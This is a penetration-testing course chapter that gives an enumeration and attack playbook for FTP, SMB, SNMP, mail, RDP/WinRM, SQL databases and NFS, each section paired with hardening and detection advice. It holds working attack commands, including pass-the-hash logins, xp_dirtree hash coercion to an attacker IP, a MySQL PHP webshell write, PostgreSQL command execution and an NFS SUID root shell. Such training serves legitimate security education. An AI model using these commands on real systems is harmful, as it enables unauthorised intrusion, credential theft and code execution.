---
title: "Service & Protocol Attacks (FTP, SMB, DNS, Email, RDP & Databases)"
description: "First-principles protocol enumeration and attack playbook for FTP, SMB/NetBIOS, SNMP, SMTP/IMAP/POP3, RDP, WinRM, MSSQL, MySQL, PostgreSQL, and NFS—complete tool syntax, flag breakdowns, and defensive hardening."
chapter: 2
phase: "Service Attack Surface"
difficulty: "foundational"
order: 2
tags: ["enumeration", "smb", "ftp", "rdp", "smtp", "sql", "snmp", "netexec"]
relatedLinks:
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
---

## Operational Triage Decision Tree

After port discovery finishes, triage open ports systematically by **likelihood of credential exposure, misconfiguration, and direct command execution**:

```text
Open Port Found
 ├── 21 (FTP)          ──> Anonymous login? Writable web root? Readable configs?
 ├── 22 (SSH)          ──> Banner/version, key reuse, auth methods, port forwarding
 ├── 25/110/143 (Mail) ──> VRFY/EXPN, open relay, mailbox credential reuse
 ├── 53 (DNS)          ──> AXFR, AD SRV records, internal zone leaks
 ├── 80/443/8080 (Web) ──> Tech stack, vhosts, APIs, auth bypass, upload, RCE
 ├── 139/445 (SMB)     ──> Null session, signing status, shares, GPP Groups.xml
 ├── 161 (SNMP/UDP)    ──> Community strings (public/private), process cmdlines
 ├── 1433/3306/5432    ──> Default creds, xp_cmdshell, FILE read/write, COPY PROGRAM
 ├── 2049 (NFS)        ──> showmount -e, no_root_squash, readable SSH/home dirs
 ├── 3389 (RDP)        ──> NLA status, encryption layer, PtH (Restricted Admin)
 └── 5985/5986 (WinRM) ──> Interactive PowerShell shell via evil-winrm
```

---

## 1. FTP (TCP 21)

FTP separates its **control channel** (`21/tcp`) from its **data channel** (`20/tcp` active or ephemeral high ports in passive mode) and sends both credentials and payloads in **cleartext** unless wrapped in FTPS (`990/tcp`).

```bash
# Check anonymous login, bounce attack, and system banner
nmap -sV -p 21 --script ftp-anon,ftp-bounce,ftp-syst <TARGET_IP>

# Interactive login & recursive download
ftp <TARGET_IP>          # user: anonymous / pass: anonymous
ftp> binary              # Prevents CRLF corruption of executables/archives
ftp> prompt off          # Disables per-file confirmation during mget
ftp> ls -la              # Shows hidden dotfiles (.htaccess, .env)
ftp> mget *

# Mirror entire readable FTP tree with wget
wget -r --no-parent --ftp-user=anonymous --ftp-password=anonymous ftp://<TARGET_IP>/
```

**High-value targets:** Web source code, `web.config`, `.zip`/`.bak` archives, SSH keys, or writable directories shared with HTTP (upload webshell → RCE).

**Defense:** Replace plain FTP with SFTP (`22/tcp`) or FTPS, disable anonymous read/write access, and isolate FTP directories from web roots.

---

## 2. SMB & NetBIOS (TCP 139 / 445)

SMB (`Server Message Block`) handles file/printer sharing, named pipes (`IPC$`, `svcctl`, `samr`, `lsarpc`), and Active Directory Group Policy delivery (`SYSVOL`, `NETLOGON`).

### Why SMB Signing Matters

SMB signing attaches a cryptographic signature to SMB packets so an attacker cannot modify or relay them in transit. Whether signing is required depends on OS version, SKU, and role — it is not simply "off on workstations, on for servers." As of current Microsoft defaults:

- **Windows 11 24H2 Enterprise, Pro, and Education:** SMB signing is required by default for both inbound and outbound connections.
- **Windows 11 24H2 Home:** signing is not required by default for either direction.
- **Windows Server 2025:** outbound SMB signing is required by default; inbound signing is not required by default.
- Older Windows client and server versions may have different defaults (historically signing was often enabled but not required on many systems).

When SMB signing is not required, an attacker who can coerce or intercept NTLM authentication can execute **NTLM Relay** attacks (`Responder` + `impacket-ntlmrelayx`). Always verify the actual `signing:True/False` and `signing_required` output rather than assuming a version's default; and note that SMB signing protects SMB specifically, not other relay targets such as LDAP or HTTP. Standalone hosts without a domain may still enforce signing locally for SMB; domain policy can override defaults.

### Complete SMB Enumeration Workflow (`NetExec`, `smbclient`, `enum4linux-ng`)

```bash
# 1. Unauthenticated triage (OS, domain, build, SMBv1, signing status)
nxc smb <TARGET_IP>

# 2. Null & Guest session share enumeration
nxc smb <TARGET_IP> -u '' -p '' --shares
nxc smb <TARGET_IP> -u 'guest' -p '' --shares

# 3. Authenticated enumeration (shares, users, groups, password policy, RID cycling)
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --shares
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --users
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --groups
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --pass-pol
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --rid-brute 10000

# 4. Automated spidering for sensitive files (config, password, kdbx, xml)
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' -M spider_plus --options DOWNLOAD_FLAG=True

# 5. All-in-one SMB/RPC/LDAP report (Samba/Windows)
enum4linux-ng -A <TARGET_IP>

# 6. Interactive share browsing & recursive download with smbclient
smbclient -L //<TARGET_IP> -N
smbclient //<TARGET_IP>/Replication -N -c 'recurse ON; prompt OFF; mget *'
smbclient //<TARGET_IP>/SYSVOL -U '<DOMAIN>/<USER>%<PASS>' -c 'recurse ON; prompt OFF; mget *'

# 7. Decrypt legacy Group Policy Preferences cpassword (MS14-025)
gpp-decrypt "<CPASSWORD_BASE64>"
```

**Why `gpp-decrypt` works:** Microsoft published the static 32-byte AES-256 key used to encrypt `cpassword` values inside `Groups.xml` on MSDN. Even though MS14-025 stopped new creation, legacy XML files left inside `SYSVOL` remain trivially decryptable.

**Defense:** Disable SMBv1, **require SMB signing** across servers and clients (check inbound and outbound separately, especially on Server 2025 and older clients), set `RestrictAnonymous = 1/2`, and audit `SYSVOL` for legacy GPP XML credentials.

---

## 3. SNMP (UDP 161)

SNMPv1 and v2c transmit plaintext **community strings** (`public` read-only, `private` read-write) with no cryptographic authentication. Readable MIB trees frequently leak **running process command lines containing plaintext passwords**, user lists, network tables, and installed software.

```bash
# 1. Brute-force community strings rapidly across a target list
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <TARGET_IP>

# 2. Walk targeted high-value OIDs
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.25.4.2.1.5   # hrSWRunParameters (process arguments)
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.4.1.77.1.2.25    # LanManager user accounts (Windows)
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.6.13.1.3     # Local listening TCP ports
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.1            # System info, OS, hostname, contact

# 3. Full human-readable dump (slow but thorough)
snmp-check <TARGET_IP> -c public
```

**Defense:** Migrate to SNMPv3 with `authPriv` (SHA-256 + AES), restrict UDP `161` to management VLANs only, and never pass secrets on process command lines.

---

## 4. Email Protocols (SMTP 25/465/587, POP3 110/995, IMAP 143/993)

SMTP (`VRFY`, `EXPN`, `RCPT TO`) often exposes valid employee usernames for targeted password spraying, while misconfigured relays enable phishing impersonation.

```bash
# Enumerate SMTP capabilities, open relay status, and users via Nmap
nmap -p 25,465,587 --script smtp-commands,smtp-open-relay,smtp-enum-users <TARGET_IP>

# Username enumeration with smtp-user-enum
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t <TARGET_IP>
smtp-user-enum -M RCPT -U users.txt -D corp.example -t <TARGET_IP>

# Read IMAP mailbox with recovered credentials
curl -k --url "imaps://<TARGET_IP>/INBOX" --user "<USER>:<PASS>" --request "EXAMINE INBOX"
curl -k --url "imaps://<TARGET_IP>/INBOX;UID=1" --user "<USER>:<PASS>"
```

**Defense:** Disable `VRFY`/`EXPN`, enforce authenticated TLS submission (`587`/`465`), deploy SPF/DKIM/DMARC, and alert on unexpected internal relay attempts.

---

## 5. RDP (TCP 3389) & WinRM (TCP 5985 / 5986)

- **RDP:** Graphical remote desktop. Check whether **Network Level Authentication (NLA)** is enforced (requires pre-authentication before creating a full RDP session, sharply reducing unauthenticated attack surface).
- **WinRM:** WS-Management over HTTP (`5985`) or HTTPS (`5986`). Standard administrative PowerShell remoting interface.

```bash
# RDP encryption, NLA, hostname & AD domain leak via NTLM info
nmap -p 3389 --script rdp-ntlm-info,rdp-enum-encryption <TARGET_IP>

# Interactive RDP login (clipboard + dynamic resolution)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /p:'<PASS>' /d:<DOMAIN> +clipboard /dynamic-resolution

# Pass-the-Hash over RDP (requires Restricted Admin mode enabled on target)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /pth:<NT_HASH> /d:<DOMAIN>

# Interactive WinRM shell (password or NTLM hash)
evil-winrm -i <TARGET_IP> -u '<USER>' -p '<PASS>'
evil-winrm -i <TARGET_IP> -u '<USER>' -H '<NT_HASH>'
# HTTPS WinRM with Kerberos ticket:
export KRB5CCNAME=user.ccache
evil-winrm -i dc01.corp.local -r corp.local -S
```

**Defense:** Require NLA on RDP, place RDP/WinRM behind jump hosts or VPN + MFA, enforce `Remote Desktop Users` and `Remote Management Users` least privilege, and monitor Event ID `4624` (`Logon Type 10` = RDP, `Logon Type 3` = WinRM).

---

## 6. SQL Databases (MSSQL 1433, MySQL 3306, PostgreSQL 5432)

Databases bridge application/credential access directly into **OS command execution**, **file read/write**, or **outbound NTLM hash coercion**.

### MSSQL (TCP 1433)

```bash
# Authenticate using Windows (domain/local) or SQL auth
impacket-mssqlclient <DOMAIN>/<USER>:'<PASS>'@<TARGET_IP> -windows-auth
impacket-mssqlclient sa:'<PASS>'@<TARGET_IP>

# Inside mssqlclient shell:
SQL> enum_impersonate          # Check EXECUTE AS LOGIN impersonation chains
SQL> enum_links                # Discover linked SQL servers (lateral movement!)
SQL> enable_xp_cmdshell        # Requires sysadmin
SQL> xp_cmdshell whoami

# Coerce outbound SMB auth -> capture service account Net-NTLMv2 in Responder
SQL> xp_dirtree '\\<ATTACKER_IP>\share'
```

### MySQL (TCP 3306) & PostgreSQL (TCP 5432)

```bash
# MySQL: check file read/write privileges
mysql -h <TARGET_IP> -u root -p -e "SHOW VARIABLES LIKE 'secure_file_priv';"
mysql -h <TARGET_IP> -u root -p -e "SELECT LOAD_FILE('/etc/passwd');"
mysql -h <TARGET_IP> -u root -p -e "SELECT '<?php system(\$_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/s.php';"

# PostgreSQL: OS command execution (requires superuser or pg_execute_server_program)
psql -h <TARGET_IP> -U postgres
postgres=# CREATE TABLE cmd_exec(cmd_output text);
postgres=# COPY cmd_exec FROM PROGRAM 'id';
postgres=# SELECT * FROM cmd_exec;
```

**Defense:** Run DB services under low-privileged accounts (gMSA for MSSQL), keep `xp_cmdshell` disabled, restrict `secure_file_priv`, bind DB ports only to internal app subnets, and block outbound SMB (`445/tcp`) from database servers.

---

## 7. NFS (TCP/UDP 2049)

Network File System (`NFS`) exports directories to remote hosts. If an export enables **`no_root_squash`**, a remote `root` user can write a root-owned `SUID` binary onto the mounted share and execute it locally on the target as `root`.

```bash
# Enumerate exported shares and allowed client CIDRs
showmount -e <TARGET_IP>

# Mount share locally
sudo mkdir -p /mnt/nfs
sudo mount -t nfs -o nolock <TARGET_IP>:/export /mnt/nfs

# If no_root_squash is active (from attacker root):
cp /bin/bash /mnt/nfs/rootshell && sudo chmod +s /mnt/nfs/rootshell
# On target (unprivileged): /export/rootshell -p
```

**Defense:** Enforce `root_squash` on all exports, restrict client access to explicit IPs (not `*`), and prefer NFSv4 with Kerberos (`sec=krb5p`).

---

## 8. Mechanics, Limits & Defensive Telemetry

### FTP
FTP's data connection differs by mode: **active** mode has the server connect back to a client-specified port (often blocked by client firewalls/NAT), while **passive** mode has the client connect to a server-advertised high port. The classic FTP bounce arises when the server permits `PORT` commands to arbitrary hosts (disabled in modern servers but worth testing in labs). FTP credentials, commands, and data are cleartext unless TLS is used; FTPS has explicit (AUTH TLS on port 21) and implicit (port 990) variants. Anonymous access should be verified read-only/write separately, and writable directories only matter if reachable by another service or user. FTP logs (commands, usernames, source IP) are often the primary detection source.

### SMB and NTLM Relay
SMBv1 is legacy and should be disabled; SMB2/3 supports signing and encryption, and dialect negotiation determines available features. Null sessions and guest access are restricted by modern Windows defaults (`RestrictAnonymous`, `Guest` disabled), so apparent failures may reflect policy rather than network blockage. SMB signing status reported by tools (`signing:True` vs `signing_required:True`) is not the same thing: a server may support signing without requiring it. Relay success also depends on the target accepting NTLM, the relayed identity's privileges, and whether SMB signing/EPA is required. SYSVOL `Groups.xml` `cpassword` values use a published static AES key; MS14-025 prevented creation via GPP but did not remove existing files, and they may still exist in legacy domains. SMB traffic can also be coerced via other services (`xp_dirtree`, printer coercion, etc.), so outbound SMB controls are important.

### SNMP, Email, Remote Access, and Databases
- **SNMP:** v1/v2c community strings are cleartext and act as shared passwords; restrict OIDs and allowed managers. v3 `authPriv` provides authentication and encryption, but misconfigured v3 users with weak auth/priv passwords remain testable. MIB data depends on device/vendor; command-line leakage is common on Windows/Linux hosts.
- **SMTP/POP3/IMAP:** `VRFY`/`EXPN` and `RCPT` responses vary by server and are often disabled; username enumeration results are probabilistic. Open relay tests should use only your own test addresses and respect authorization. STARTTLS/implicit TLS and SPF/DKIM/DMARC are separate from mailbox authentication; IMAP/POP credentials may work over cleartext or TLS depending on server policy.
- **RDP/WinRM:** NLA uses CredSSP, which performs authentication before session creation and can expose NTLM information during negotiation (`rdp-ntlm-info`). Pass-the-hash over RDP requires Restricted Admin mode on the target (`DisableRestrictedAdmin = 0`), and Restricted Admin itself changes credential exposure on the target. WinRM authentication and authorization depend on listeners, service configuration, and Group Policy (Allow/Deny); `evil-winrm` is convenient but generates PowerShell/WinRM logs and AMSI visibility. Logon Type 10 (RemoteInteractive) and 3 (Network) help distinguish RDP from SMB/WinRM, but types can vary by protocol path.
- **MSSQL:** Windows authentication uses the login's token; `EXECUTE AS` impersonation requires the right permission. `xp_cmdshell` must be enabled and requires sysadmin (or equivalent); linked servers can forward authentication (including to other SQL instances) depending on link login mappings and impersonation settings. `xp_dirtree`/UNC paths generate outbound SMB authentication from the SQL service account, enabling Net-NTLMv2 capture when egress allows it. SQL Server error/log and process telemetry can reveal these actions.
- **MySQL/PostgreSQL:** MySQL `LOAD_FILE`/`INTO OUTFILE` require `FILE` privilege and `secure_file_priv` constraints; writing a webshell additionally requires a webroot path and execution permissions. PostgreSQL `COPY ... FROM PROGRAM` requires superuser or membership in `pg_execute_server_program` (and `COPY TO/FROM` file requires `pg_read_server_files`/`pg_write_server_files` on modern versions). Default `postgres` superuser access is a configuration failure, not a protocol flaw.
- **NFS:** NFSv3 commonly uses `AUTH_SYS`/UID mapping, so client-supplied UIDs are trusted according to export rules; `root_squash` maps UID 0 to `nobody`, while `no_root_squash` preserves root ownership on exported files. NFSv4 with Kerberos (`sec=krb5/krb5i/krb5p`) changes the trust model. Export restrictions by IP can be spoofed or bypassed on flat networks; firewall and strong authentication matter.

### Defensive Telemetry
Protocol logs are protocol-specific: FTP command logs, SMB access/audit logs and `4624`/`5140` events, SNMP device logs, mail server logs, RDP/WinRM operational logs, and database audit/error logs. Watch for credential stuffing/spraying patterns, unusual service-account logons, outbound SMB from database/web servers, new database logins from unexpected hosts, and configuration changes enabling risky features (`xp_cmdshell`, `COPY PROGRAM` use, anonymous FTP). Correlation with network flow and endpoint process telemetry catches post-exploitation even when protocol logs are sparse.

---

## References

- Microsoft Learn — [Overview of SMB Signing (`[MS-SMB2]`)](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing)
- Microsoft Security Bulletin — [MS14-025: Vulnerability in Group Policy Preferences](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2014/ms14-025)
- NetExec Documentation — [Official `nxc` Wiki](https://www.netexec.wiki/)
- MITRE ATT&CK — [T1135: Network Share Discovery](https://attack.mitre.org/techniques/T1135/) & [T1021: Remote Services](https://attack.mitre.org/techniques/T1021/)
- Microsoft Learn — [Remote Credential Guard (and Restricted Admin mode comparison)](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
